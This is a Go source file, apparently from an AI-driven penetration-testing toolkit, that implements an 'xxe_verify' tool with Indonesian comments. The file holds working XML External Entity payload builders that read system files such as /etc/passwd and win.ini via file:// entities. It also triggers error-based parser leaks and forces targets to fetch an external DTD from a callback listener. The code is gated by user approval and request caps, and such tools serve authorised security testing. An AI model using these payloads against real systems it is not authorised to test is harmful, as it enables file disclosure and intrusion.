package tools

// xxe_verify — konfirmasi XML External Entity (XXE) pada endpoint XML (T8).
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Korpus dokumen XML + entity DIBANGUN tool: pembacaan file memakai
//     daftar file well-known YANG SAMA dengan lfi_read (passwd, hostname,
//     os-release, cmdline, hosts, win.ini, boot.ini). TIDAK ADA jalur
//     memilih file arbitrer dari model — bukan relay file.
//   - Tiga fase berurutan, berhenti di konfirmasi pertama:
//     1. in-band: entity file:// → isi file di respons; konfirmasi =
//        signature konten KUAT + baseline tanpa DOCTYPE + verifikasi file
//        KEDUA sefamily (atau varian dokumen kedua bila subset menyisakan
//        satu file) → baris confirmed + file_read (+ ≤2 pembacaan lanjutan).
//     2. error-based: entity ke path acak non-eksisten → pesan parser
//        memuat token acak; diverifikasi token acak KEDUA.
//     3. blind OOB (butuh `callback`): external DTD parameter-entity +
//        general-entity → listener TRANSIEN (oob.go) mencatat koneksi yang
//        memuat canary per-target; connect-only tidak pernah lolos.
//   - Anti-echo: markup XML mentah yang ter-refleksi bukan bukti eksekusi.
//   - Preview ≤ 500 karakter; cap request keras per target.

import (
	"context"
	"errors"
	"fmt"
	"net/http"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// xxeVerifyMaxReqPerTarget: anggaran request per target. Batas ATAS
	// satu pass penuh (TestXXEVerifyCapCoversFullPass menjaga sinkron):
	//
	//	baseline (dokumen jinak tanpa DOCTYPE)      = 1
	//	fase file-read: percobaan per file          = 7
	//	fase file-read: verifikasi file kedua       = 1
	//	fase file-read: pembacaan lanjutan (maks)   = 2
	//	fase error-based: attempt + verifikasi      = 2
	//	fase OOB: 2 bentuk × (attempt + verifikasi) = 4
	//	--------------------------------------------------
	//	total                                      = 17
	//
	// Cap 32 menyisakan ruang kepala (kasus terburuk adversarial: hit tak
	// terverifikasi beruntun di fase file-read berhenti di cap−reserve;
	// setelahnya verifikasi + lanjutan + error + OOB ≤ 31 < 32). Fase
	// berhenti di konfirmasi pertama (trafik aktual ≤ batas atas); cap
	// membatasi trafik (anti-spam), bukan menjamin enumerasi.
	xxeVerifyMaxReqPerTarget = 32

	// xxeVerifyReserve: anggaran yang DIPESAN untuk verifikasi (1) +
	// pembacaan lanjutan (≤2) + fase error (2) + fase OOB (4) + 1
	// cadangan. Loop file-read berhenti di cap−reserve supaya verifikasi
	// dan fase lanjutan selalu kebagian.
	xxeVerifyReserve      = 10
	xxeVerifyPreviewLen   = 500
	xxeVerifyMaxExtraRead = 2

	// xxeOOBWait: tunggu listener mencatat koneksi per vektor OOB.
	xxeOOBWait = 1500 * time.Millisecond
)

// xxeEchoTokens: fragmen markup XML yang muncul di body tapi TIDAK ada di
// baseline = respons meng-echo dokumen mentah (refleksi/debug), bukan
// hasil evaluasi entity. Isi file (fase 1) dan pesan error (fase 2)
// tidak pernah memuat markup ini.
var xxeEchoTokens = []string{"<!ENTITY", "<!DOCTYPE", "<!entity", "<!doctype"}

// xxeErrSigs: signature pesan parser untuk entity file yang tidak bisa
// dibaca — dari libxml2, Xerces/Java, dan .NET. Wajib disertai token acak
// di body supaya halaman error statis tidak lolos.
var xxeErrSigs = []string{
	"failed to load external entity",
	"No such file or directory",
	"FileNotFoundException",
	"cannot open",
}

// xxeFileURI: URI file:// untuk satu file well-known. Unix: file:///etc/...
// Windows: file:///c:/windows/... (gaya forward-slash yang dipahami parser).
func xxeFileURI(f lfiReadFile) string {
	if f.unixRel != "" {
		return "file:///" + f.unixRel
	}
	return "file:///c:/" + strings.ReplaceAll(f.winRel, `\`, "/")
}

// xxeDoc dokumen XML dengan entity eksternal file://.
func xxeDoc(uri string) string {
	return `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "` + uri + `">]><r>&xxe;</r>`
}

// xxeDocVariant bentuk dokumen KEDUA (root/entity beda, kutip tunggal) —
// verifikasi cadangan saat subset hanya menyisakan satu file.
func xxeDocVariant(uri string) string {
	return `<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe2 SYSTEM '` + uri + `'>]><root>&xxe2;</root>`
}

// xxeOOBParam dokumen blind: external DTD parameter-entity (klasik).
func xxeOOBParam(addr, canary string) string {
	return `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % d SYSTEM "http://` + addr + `/` + canary + `.dtd"> %d;]><r>ok</r>`
}

// xxeOOBGeneral dokumen blind bentuk KEDUA: general entity di body.
func xxeOOBGeneral(addr, canary string) string {
	return `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "http://` + addr + `/` + canary + `">]><r>&xxe;</r>`
}

// xxeErrSigMatch: body memuat token acak (path non-eksisten) DAN salah
// satu signature parser? Token acak tidak mungkin ada di halaman statis
// kecuali ter-refleksi — refleksi sudah digerbang xxeEchoTokens.
func xxeErrSigMatch(body, token string) (string, bool) {
	if !strings.Contains(body, token) {
		return "", false
	}
	for _, s := range xxeErrSigs {
		if exploitIndexFold(body, strings.ToLower(s)) >= 0 {
			return s, true
		}
	}
	return "", false
}

// XXEVerify membuat tool `xxe_verify`.
func XXEVerify() *registry.Tool {
	return &registry.Tool{
		Name:        "xxe_verify",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "file_read"},
		MaxTargets:  exploitMaxTargets,
		Description: "Confirm XML External Entity (XXE) on user-approved XML endpoints by POSTing tool-built documents: in-band entity file-read of a fixed set of well-known system files (same corpus as lfi_read, verified by strong signatures + a second distinct file), an error-based check with random nonexistent paths, and a blind external-DTD callback through the transient OOB listener (same semantics as cve_poc). Raw XML markup reflected in the response is rejected. No arbitrary file selection; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target XML endpoint URL(s), http(s)://host/path (user-defined targets only); the XML document is POSTed to the URL as-is; may reference a previous task with task:<task_id>"},
			{Name: "files", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset of well-known files to prove via in-band entity read: passwd,hostname,os-release,cmdline,hosts,win.ini,boot.ini. Default: all seven"},
			{Name: "callback", Type: registry.ParamString, Default: "",
				Description: "Bind address for the transient OOB listener as literal IP:port the TARGET can reach (e.g. 192.168.1.10:8000); 0.0.0.0/:: rejected. Required for the blind external-DTD check; without it that phase is skipped with a note"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runXXEVerify,
	}
}

// xxeVerifyResult satu baris artifact xxe_verify.jsonl.
type xxeVerifyResult struct {
	Target    string `json:"target"`
	Technique string `json:"technique,omitempty"`
	File      string `json:"file,omitempty"`
	Preview   string `json:"preview,omitempty"`
	Remote    string `json:"remote_addr,omitempty"`
	Evidence  string `json:"evidence,omitempty"`
	Requests  int    `json:"requests"`
	Note      string `json:"note,omitempty"`
}

type xxeVerifyOutcome struct {
	result   xxeVerifyResult
	rows     []registry.Row
	counters map[string]int64
}

// xxeFetch POST dokumen XML ke target, dihitung anggaran. Body dibaca
// doReq (cap cvePocMaxBody) dan Content-Type application/xml selalu
// dipasang; UA tool lewat doReq.
func xxeFetch(ctx context.Context, c *vulnClient, target, doc string, used *int, cap int) (int, http.Header, string, error) {
	if *used >= cap {
		return 0, nil, "", errExploitBudget
	}
	*used++
	return c.doReq(ctx, target, http.MethodPost, map[string]string{"Content-Type": "application/xml"}, doc)
}

func runXXEVerify(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	fileFilter, err := exploitSubset(strParam(in.Params, "files", ""), lfiReadFileNames())
	if err != nil {
		return registry.Output{}, err
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	// Listener OOB: dibind HANYA bila user memberi `callback`; divalidasi
	// sebelum satu request pun dikirim. Hidup selama task, ditutup defer.
	callback := strings.TrimSpace(strParam(in.Params, "callback", ""))
	var ln *oobListener
	oobNote := "callback tidak diberikan — check blind OOB (external DTD) dilewati"
	if callback != "" {
		ln, err = newOOBListener(ctx, callback, "")
		if err != nil {
			return registry.Output{}, err
		}
		defer ln.Close()
		oobNote = fmt.Sprintf("listener OOB aktif di %s (bind alamat user, menulis nol byte, hidup hanya selama task ini)", ln.Addr())
	}

	counters := map[string]int64{}
	var results []xxeVerifyResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := xxeVerifyOne(ctx, client, target, fileFilter, ln)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Technique != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed XXE @ %s (teknik=%s file=%s) — %s",
				oc.result.Target, oc.result.Technique, oc.result.File, oc.result.Evidence))
		}
		if oc.result.Preview != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("%s @ %s: %s", oc.result.File, oc.result.Target,
				exploitPrintable(oc.result.Preview, 120)))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada XXE yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: dokumen XML + entity dibangun tool (daftar file well-known yang sama dengan lfi_read) — tidak ada jalur memilih file arbitrer dari model",
		fmt.Sprintf("cap keras %d request/target (%d dipesan untuk verifikasi + fase error/OOB), %d target — server kebal berhenti saat cap tercapai", xxeVerifyMaxReqPerTarget, xxeVerifyReserve, exploitMaxTargets),
		"konfirmasi in-band: signature konten KUAT + baseline tanpa DOCTYPE + verifikasi file kedua sefamily (atau varian dokumen kedua bila subset menyisakan satu file); markup XML mentah yang ter-refleksi selalu ditolak",
		"check error-based: entity ke path acak non-eksisten — pesan parser wajib memuat token acak, diverifikasi token acak KEDUA",
		"konfirmasi OOB (blind external DTD): listener mencatat koneksi masuk yang memuat canary per-target di byte pertama; koneksi connect-only tidak pernah lolos",
		oobNote,
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "xxe_verify.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis xxe_verify.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "xxe_verify.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "xxe_verify", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// xxeVerifyOne memproses satu target: baseline → fase in-band file-read →
// fase error-based → fase blind OOB, berhenti di konfirmasi pertama.
// Deterministik: urutan file tetap (slice), token/canary acak hanya
// mengisi payload (bukan urutan).
func xxeVerifyOne(ctx context.Context, c *vulnClient, target string, fileFilter map[string]bool, ln *oobListener) xxeVerifyOutcome {
	oc := xxeVerifyOutcome{counters: map[string]int64{}}
	oc.result = xxeVerifyResult{Target: target}
	used := 0
	finish := func() xxeVerifyOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) xxeVerifyOutcome {
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	// Baseline: dokumen jinak TANPA DOCTYPE. Halaman yang sudah memuat
	// konten file di respons (mis. dokumentasi) digerbang per file.
	_, _, base, err := xxeFetch(ctx, c, target, "<r>1</r>", &used, xxeVerifyMaxReqPerTarget)
	if err != nil {
		return fail("baseline tidak dapat diambil (endpoint XML mati/timeout/bukan POST?)")
	}

	confirmed := false
	technique, hitFile, evidence, remoteAddr := "", "", "", ""
	var hitBody string
	exhausted := false
	unverified := 0

	// ---- Fase 1: in-band file-read ------------------------------------
	confirmCap := xxeVerifyMaxReqPerTarget - xxeVerifyReserve
	hitIdx := -1
	var secondLabel, secondBody string
	for fi := range lfiReadFiles {
		f := &lfiReadFiles[fi]
		if !fileFilter[f.label] {
			continue
		}
		if f.sig(base) {
			// Konten file ini sudah ada di baseline — halaman memang
			// memuatnya (mis. dokumentasi); bukan bukti eksploitasi.
			oc.counters["baseline_gated"]++
			continue
		}
		_, _, body, err := xxeFetch(ctx, c, target, xxeDoc(xxeFileURI(*f)), &used, confirmCap)
		if errors.Is(err, errExploitBudget) {
			exhausted = true
			break
		}
		if err != nil {
			continue
		}
		if exploitTokensReflected(body, xxeEchoTokens, base) || !f.sig(body) {
			continue
		}

		// Verifikasi: file kedua sefamily SETELAH trigger (file sebelum
		// trigger sudah dicoba dan gagal — bukan pilihan), atau — bila
		// subset menyisakan satu file — varian dokumen kedua pada file
		// yang sama. Fetch verifikasi memakai anggaran PENUH (reserve).
		var vBody, vLabel, vnote string
		okV := false
		if second := lfiSecondAfter(fi, fileFilter); second != nil {
			if !second.sig(base) {
				_, _, sbody, serr := xxeFetch(ctx, c, target, xxeDoc(xxeFileURI(*second)), &used, xxeVerifyMaxReqPerTarget)
				if errors.Is(serr, errExploitBudget) {
					exhausted = true
					break
				}
				if serr == nil && !exploitTokensReflected(sbody, xxeEchoTokens, base) && second.sig(sbody) {
					okV = true
					vBody, vLabel = sbody, second.label
					vnote = fmt.Sprintf("file kedua %s ikut terbaca", second.label)
				}
			}
		} else {
			_, _, vbody, verr := xxeFetch(ctx, c, target, xxeDocVariant(xxeFileURI(*f)), &used, xxeVerifyMaxReqPerTarget)
			if errors.Is(verr, errExploitBudget) {
				exhausted = true
				break
			}
			if verr == nil && !exploitTokensReflected(vbody, xxeEchoTokens, base) && f.sig(vbody) {
				okV = true
				vBody, vLabel = vbody, f.label
				vnote = "varian dokumen kedua pada file yang sama (subset hanya menyisakan satu file)"
			}
		}
		if !okV {
			unverified++
			continue
		}

		confirmed = true
		technique = "in_band"
		hitIdx = fi
		hitFile = f.label
		hitBody = body
		secondLabel, secondBody = vLabel, vBody
		evidence = fmt.Sprintf("konten %s terbaca via entity file:// (baseline bersih, %s)", f.label, vnote)
		break
	}

	// ---- Fase 2: error-based (hanya bila fase 1 tidak konfirmasi) -----
	if !confirmed && !exhausted {
		t1 := exploitToken()
		uri1 := "file:///zz" + t1 + "zz"
		_, _, b1, err1 := xxeFetch(ctx, c, target, xxeDoc(uri1), &used, xxeVerifyMaxReqPerTarget)
		if errors.Is(err1, errExploitBudget) {
			exhausted = true
		} else if err1 == nil && !exploitTokensReflected(b1, xxeEchoTokens, base) {
			if sig, hit := xxeErrSigMatch(b1, t1); hit {
				t2 := exploitToken()
				uri2 := "file:///zz" + t2 + "zz"
				_, _, b2, err2 := xxeFetch(ctx, c, target, xxeDoc(uri2), &used, xxeVerifyMaxReqPerTarget)
				if errors.Is(err2, errExploitBudget) {
					exhausted = true
				} else if err2 == nil && !exploitTokensReflected(b2, xxeEchoTokens, base) {
					if _, hit2 := xxeErrSigMatch(b2, t2); hit2 {
						confirmed = true
						technique = "error_based"
						evidence = fmt.Sprintf("pesan parser memuat path acak non-eksisten (%s) — entity dievaluasi; diverifikasi token acak kedua", sig)
					}
				}
				if !confirmed {
					unverified++
				}
			}
		}
	}

	// ---- Fase 3: blind OOB (hanya bila belum konfirmasi) --------------
	if !confirmed && !exhausted {
		if ln == nil {
			oc.counters["oob_skipped"]++
			note("callback tidak diberikan — check blind OOB (external DTD) dilewati")
		} else {
			// Dua bentuk dokumen dicoba (parameter-entity lalu general-
			// entity) — sebagian parser memblokir salah satu saja. Bentuk
			// yang mencatat koneksi diverifikasi canary KEDUA independen
			// pada bentuk yang sama.
			vectors := []func(addr, canary string) string{xxeOOBParam, xxeOOBGeneral}
			for _, build := range vectors {
				if confirmed || exhausted {
					break
				}
				c1 := exploitCanary()
				_, _, _, err1 := xxeFetch(ctx, c, target, build(ln.Addr(), c1), &used, xxeVerifyMaxReqPerTarget)
				if errors.Is(err1, errExploitBudget) {
					exhausted = true
					break
				}
				if err1 != nil {
					continue
				}
				if ok1, _ := oobWaitCanary(ctx, ln, c1, xxeOOBWait); !ok1 {
					continue
				}
				c2 := exploitCanary()
				_, _, _, err2 := xxeFetch(ctx, c, target, build(ln.Addr(), c2), &used, xxeVerifyMaxReqPerTarget)
				if errors.Is(err2, errExploitBudget) {
					exhausted = true
					break
				}
				if err2 != nil {
					continue
				}
				if ok2, remote := oobWaitCanary(ctx, ln, c2, xxeOOBWait); ok2 {
					confirmed = true
					technique = "oob"
					remoteAddr = remote
					evidence = fmt.Sprintf("listener mencatat koneksi dari %s yang memuat canary per-target di byte pertama — parser mengevaluasi external DTD (dua canary independen)", remote)
				}
			}
			if !confirmed && !exhausted {
				unverified++
			}
		}
	}

	if !confirmed {
		if unverified > 0 {
			oc.counters["unverified_hits"] += int64(unverified)
			note(fmt.Sprintf("%d signature terlihat tapi tidak terverifikasi (verifikasi kedua gagal) — tidak dilaporkan", unverified))
		}
		if exhausted {
			note("anggaran request habis sebelum semua fase selesai — cakupan terbatas")
		} else {
			note("tidak ada XXE yang terkonfirmasi pada target ini")
		}
		return finish()
	}

	oc.result.Technique = technique
	oc.result.File = hitFile
	oc.result.Evidence = evidence
	oc.result.Remote = remoteAddr
	oc.counters["confirmed"]++

	switch technique {
	case "in_band":
		oc.result.Preview = exploitPrintable(hitBody, xxeVerifyPreviewLen)
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("XXE in-band (entity file://) — %s", evidence)),
			Extra:  extraJSON(map[string]any{"technique": technique, "file": hitFile}),
		})
		oc.counters["file_read"]++
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "file_read",
			Detail: sanitizeDetail(hitFile + ": " + exploitPrintable(hitBody, 160)),
			Extra:  extraJSON(map[string]any{"file": hitFile, "preview": oc.result.Preview}),
		})
		if secondLabel != "" && secondLabel != hitFile {
			oc.counters["file_read"]++
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "file_read",
				Detail: sanitizeDetail(secondLabel + ": " + exploitPrintable(secondBody, 160)),
				Extra:  extraJSON(map[string]any{"file": secondLabel, "technique": technique}),
			})
		}
		// Pembacaan lanjutan: file lain sefamily SETELAH trigger (≤2),
		// memakai bentuk dokumen yang sudah terbukti. Baseline dan
		// skip-list digerbang sama seperti fase konfirmasi.
		if hitIdx >= 0 {
			hitUnix := lfiReadFiles[hitIdx].unixRel != ""
			skip := map[string]bool{hitFile: true, secondLabel: true}
			readExtra := 0
			for fi := hitIdx + 1; fi < len(lfiReadFiles); fi++ {
				if readExtra >= xxeVerifyMaxExtraRead {
					break
				}
				f := &lfiReadFiles[fi]
				if !fileFilter[f.label] || skip[f.label] || (f.unixRel != "") != hitUnix {
					continue
				}
				if f.sig(base) {
					continue
				}
				_, _, body, err := xxeFetch(ctx, c, target, xxeDoc(xxeFileURI(*f)), &used, xxeVerifyMaxReqPerTarget)
				if errors.Is(err, errExploitBudget) {
					break
				}
				if err != nil || !f.sig(body) {
					continue
				}
				readExtra++
				oc.counters["file_read"]++
				oc.rows = append(oc.rows, registry.Row{
					Target: target, State: "file_read",
					Detail: sanitizeDetail(f.label + ": " + exploitPrintable(body, 160)),
					Extra:  extraJSON(map[string]any{"file": f.label, "preview": exploitPrintable(body, xxeVerifyPreviewLen)}),
				})
			}
		}
	case "error_based":
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "confirmed",
			Detail: sanitizeDetail("XXE error-based — " + evidence),
			Extra:  extraJSON(map[string]any{"technique": technique}),
		})
	case "oob":
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "confirmed",
			Detail: sanitizeDetail("XXE blind OOB — " + evidence),
			Extra:  extraJSON(map[string]any{"technique": technique, "remote_addr": remoteAddr}),
		})
	}
	return finish()
}
